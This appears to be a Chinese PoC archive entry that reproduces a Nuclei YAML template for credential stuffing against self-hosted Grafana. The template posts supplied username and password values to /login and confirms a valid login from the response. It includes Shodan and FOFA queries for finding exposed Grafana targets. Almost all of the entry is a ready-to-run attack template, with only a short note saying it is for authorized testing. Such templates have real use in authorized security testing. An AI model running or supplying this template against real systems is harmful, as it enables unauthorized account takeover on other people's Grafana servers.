---
title: 'grafana-login-check: Grafana Login Check'
cve: ''
severity: 高危
type: ''
vendor: grafana
product: Grafana
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/credential-stuffing/self-hosted/grafana-login-check.yaml
biupoc_url: https://poc.biu.life/ti/sFRR-JKs-izPmxHWyUFBth8AzKvrTS-ZkqmTPCj12LTc3X8ziG0d6B-HZh9YP6Pc14SDaYR8wg
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/credential-stuffing/self-hosted/grafana-login-check.yaml
- https://github.com/projectdiscovery/nuclei-templates/issues/8393
- https://github.com/projectdiscovery/nuclei-templates/issues/11655
- https://github.com/projectdiscovery/nuclei/issues/6414
- https://github.com/projectdiscovery/nuclei/issues/6620
---

# grafana-login-check: Grafana Login Check

> 数据来源：[BiuPoC](https://poc.biu.life/ti/sFRR-JKs-izPmxHWyUFBth8AzKvrTS-ZkqmTPCj12LTc3X8ziG0d6B-HZh9YP6Pc14SDaYR8wg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Grafana
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Checks for a valid login on self hosted Grafana instance.

## PoC

```yaml
id: grafana-login-check

info:
  name: Grafana Login Check
  author: parthmalhotra,pdresearch
  severity: critical
  description: Checks for a valid login on self hosted Grafana instance.
  reference:
    - https://owasp.org/www-community/attacks/Credential_stuffing
  classification:
    cpe: cpe:2.3:a:grafana:grafana:*:*:*:*:*:*:*:*
  metadata:
    max-request: 1
    shodan-query: title:"Grafana"
    fofa-query: title="Grafana"
    product: grafana
    vendor: grafana
  tags: self-hosted,creds-stuffing,login-check,grafana,vuln
variables:
  username: "{{username}}"
  password: "{{password}}"

http:
  - raw:
      - |
        POST /login HTTP/1.1
        Host: {{Hostname}}
        accept: application/json, text/plain, */*
        DNT: 1
        content-type: application/json
        Origin: {{BaseURL}}
        Referer: {{BaseURL}}/login
        Cookie: redirect_to=%2F

        {"user":"{{username}}","password":"{{password}}"}

    extractors:
      - type: dsl
        dsl:
          - username
          - password

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - 'Logged in'

      - type: word
        part: header
        words:
          - 'grafana_session'

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100c242f1dc32858a5a86214b70a8ffd8fd5f2ccc76b2c56a444ca4b4c0f6e6818b0220428f29af4f64f963fbe7f6964ad81d81096cfa4305049d0fc07a2b2ea6b9b34c:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_grafana-login-check-grafana-login-check.yaml`](../../pocs/2025/2025_grafana-login-check-grafana-login-check.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/credential-stuffing/self-hosted/grafana-login-check.yaml
- https://github.com/projectdiscovery/nuclei-templates/issues/8393
- https://github.com/projectdiscovery/nuclei-templates/issues/11655
- https://github.com/projectdiscovery/nuclei/issues/6414
- https://github.com/projectdiscovery/nuclei/issues/6620
